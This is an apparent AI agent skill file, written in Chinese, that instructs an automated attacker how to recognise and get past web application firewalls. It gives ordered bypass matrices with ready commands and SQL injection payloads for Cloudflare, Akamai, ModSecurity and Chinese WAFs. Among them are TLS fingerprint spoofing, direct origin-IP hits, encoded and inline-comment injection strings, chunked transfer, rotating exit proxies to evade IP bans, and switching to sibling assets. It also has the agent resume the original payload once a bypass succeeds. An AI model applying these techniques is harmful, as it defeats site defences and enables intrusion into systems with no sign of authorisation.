---
name: waf-bypass
description: 拦截识别与绕过。命中 403/406/418/429/503/连接重置、Cloudflare 挑战页、Access Denied、验证码、拦截文案时调用：先判拦截类型与厂商，再按矩阵逐条变形（每条只改一个变量），连续失败则换入口/协议/层/载体。含 Cloudflare、Akamai、ModSecurity、阿里云/腾讯/安全狗的对应手法。
---

# waf-bypass（拦截识别与绕过）

## 第一步：判拦截，不判目标

被拦时最常见的错误是「认为这个路径不存在 / 这个注入点没有漏洞」。先做三件事：

| 看什么 | 怎么判 |
|---|---|
| 状态码 | 403/406/418/429/503/0（连接重置）= 疑似拦截；200 也可能是挑战页 |
| 响应头 | `cf-ray` / `cf-mitigated` / `akamai-ghost` / `x-amzn-waf` / `safedog` / `acw_sc__v2` |
| 正文 | `Just a moment` / `Attention Required` / `Access Denied` / `Not Acceptable` / `拦截` / `人机验证` |

对照实验（必做，一次）：

```bash
curl -s -o /dev/null -w 'browser=%{http_code}\n' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124' 'https://T/'
curl -s -o /dev/null -w 'curl   =%{http_code}\n' 'https://T/'
```

两次差异大 = 按 UA/指纹拦；两次都 403 = 目标侧规则或 IP 封禁。

## 第二步：按类型取矩阵

### Cloudflare / Akamai（挑战页、1020/1015）

| 顺序 | 改什么 | 命令 |
|---|---|---|
| 1 | TLS 指纹（JA3/JA4） | `curl_cffi --impersonate chrome124 -s -o /dev/null -w '%{http_code}\n' 'https://T/'` |
| 2 | UA + Accept-Language 补全 | `curl -H 'User-Agent: Mozilla/5.0 ... Chrome/124' -H 'Accept-Language: zh-CN,zh;q=0.9' ...` |
| 3 | 强制 HTTP/2 | `curl --http2 ...` |
| 4 | 直打源站（绕过 CDN 整层） | `curl -k -H 'Host: T' 'https://ORIGIN_IP/'` |

**TLS 指纹是主要判据**：只改 UA 不改 ClientHello，多数 managed challenge 仍会拦。

### ModSecurity / OWASP CRS

| 顺序 | 改什么 | 命令 |
|---|---|---|
| 1 | 双 URL 编码 | `?id=1%2527%2520OR%25201%253D1` |
| 2 | 换方法 | `-X PUT --data-binary 'id=1%27'` |
| 3 | 非 UTF-8 字符集 | `-H 'Content-Type: application/x-www-form-urlencoded; charset=ibm037'` |
| 4 | 分块传输 | `-H 'Transfer-Encoding: chunked'` |

CRS 只解一层编码是众所周知的弱点；分块则绕过 body inspection。

### 阿里云 / 腾讯 / 安全狗 / 360（国产 WAF）

| 顺序 | 改什么 | 命令 |
|---|---|---|
| 1 | 参数污染（重复参数） | `?id=1&id=1%20and%201=1` |
| 2 | MySQL 内联注释 | `?id=1/*!50000and*/1=1` |
| 3 | 关键字逐字节编码 | `?id=1%20%61nd%201=1` |
| 4 | 换方法 / 换 Content-Type | `-X PATCH` / `application/json` |

### 限流（429）

```bash
for i in $(seq 1 3); do curl -s -o /dev/null -w "%{http_code} %{time_total}\n" 'https://T/'; sleep 8; done
```

先量出恢复窗口再谈绕过；换出口验证是 IP 级还是会话级。

### IP 封禁（连接重置 / 持续 0）

同 IP 重打只会延长封禁。唯一有效动作：换出口。

```bash
curl -s -o /dev/null -w '%{http_code}\n' -x socks5h://127.0.0.1:1080 'https://T/'
```

## 第三步：连续失败 → 换层（不要在同一入口耗）

| 顺序 | 换什么 | 具体 |
|---|---|---|
| 1 | 换入口 | 旧版路径 `/api/v1/` `/old/` `/backup/`；不同方法；不同参数位 |
| 2 | 换协议 | HTTP/1.1 ↔ HTTP/2 ↔ WebSocket（wss 握手常不过正文规则） |
| 3 | 换层 | 直打源站 IP；或经内网跳板（WAF 只拦边界） |
| 4 | 换载体 | 注入放 header：`X-Forwarded-For` / `Referer` / `Cookie` / 文件名 / JSON 深层键 |
| 5 | 换时序 | 分块慢速（每 2s 一个 chunk）；先建合法会话再打 |
| 6 | 换目标 | 同指纹的兄弟资产（同 C 段、同证书、同 favicon hash）规则往往更松 |

## 判据（什么时候算绕过成功）

```
code=200 且响应体不再是拦截页  → 该条生效，继续原 payload
连续 3 条 matrix 项都 403/0    → 判定该入口硬封，换层
换层后 code=200                → 立刻写 fact：「哪一层是通的」
```

## 记录要求

每次拦截都要落 evidence：

```
[拦截] 403 / cloudflare / 判据 cf-ray, just a moment
[绕过] 试 1 TLS 指纹(curl_cffi) → 403；试 2 UA+AL → 200 ✔
[结论] 该站按 UA 白名单放行，TLS 未校验；可继续原 payload
```

这条记录的价值高于「多打一个洞」——它省掉其他 worker 的全部试错。